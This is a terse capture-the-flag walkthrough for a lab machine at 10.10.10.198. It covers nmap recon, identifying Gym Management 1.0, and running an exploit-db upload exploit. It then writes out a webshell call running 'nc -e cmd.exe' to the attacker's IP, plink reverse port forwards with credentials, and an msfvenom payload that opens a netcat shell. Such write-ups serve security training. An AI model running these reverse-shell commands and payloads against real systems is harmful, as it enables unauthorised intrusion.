Target IP - 10.10.10.198

Recon:
Nmap -A -Pn -vv 10.10.10.198

Port 8080 came up as open with version info.

With this info we can start the exploitation service.

Enumeration:

Go to the webpage at 10.10.10.198:8080 and scout the pages.
Contact page shows information on software management used such as "Gym Management 1.0"
Search for this on exploit-db and download exploit.

Exploitation:

Open up the exploit file and it tells you that /upload.php isnt secured.

Go to terminal and enter in python 48506.py target_ip and run exploit

On the browser enter in 10.10.10.198:8080/upload/kamehameha.php?telepathy=nc -e cmd.exe Your IP 4444

On terminal nc -nvlp 4444

Once in webshell, go to powershell and try plink.
plink.exe -l root -pw toor 10.10.x.x -R 8888:127.0.0.1:8888
plink.exe -ssh kali@10.10.x.x -R 8888:127.0.0.1:8888

msfvenom -p windows/exec CMD='C:\xampp\htdocs\gym\upload\nc.exe 10.10.14.36 8888 -e cmd.exe' -b '\x00\x0a\x0d' -f py -v payload